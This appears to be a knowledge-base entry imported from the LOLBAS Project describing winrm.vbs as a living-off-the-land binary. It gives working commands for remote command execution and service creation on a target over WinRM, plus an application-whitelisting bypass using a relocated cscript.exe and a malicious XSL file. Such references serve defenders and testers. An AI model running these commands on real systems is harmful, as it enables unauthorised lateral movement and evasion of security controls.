---
title: "winrm.vbs (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, awl-bypass, execute]
---
# winrm.vbs

Script used for manage Windows RM settings

## How attackers use it
- **Execute** (T1216): Lateral movement/Remote Command Execution via WMI Win32_Process class over the WinRM protocol
  `winrm invoke Create wmicimv2/Win32_Process @{CommandLine="{CMD}"} -r:http://target:5985`
- **Execute** (T1216): Lateral movement/Remote Command Execution via WMI Win32_Service class over the WinRM protocol
  `winrm invoke Create wmicimv2/Win32_Service @{Name="Evil";DisplayName="Evil";PathName="{CMD}"} -r:http://acmedc:5985 && winrm invoke StartService wmicimv2/Win32_Service?Name=Evil -r:http://acmedc:5985`
- **AWL Bypass** (T1220): Bypass AWL solutions by copying cscript.exe to an attacker-controlled location; creating a malicious WsmPty.xsl in the same location, and executing winrm.vbs via the relocated cscript.exe.
  `%SystemDrive%\BypassDir\cscript //nologo %windir%\System32\winrm.vbs get wmicimv2/Win32_Process?Handle=4 -format:pretty`

## Normal locations
- `C:\Windows\System32\winrm.vbs`
- `C:\Windows\SysWOW64\winrm.vbs`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
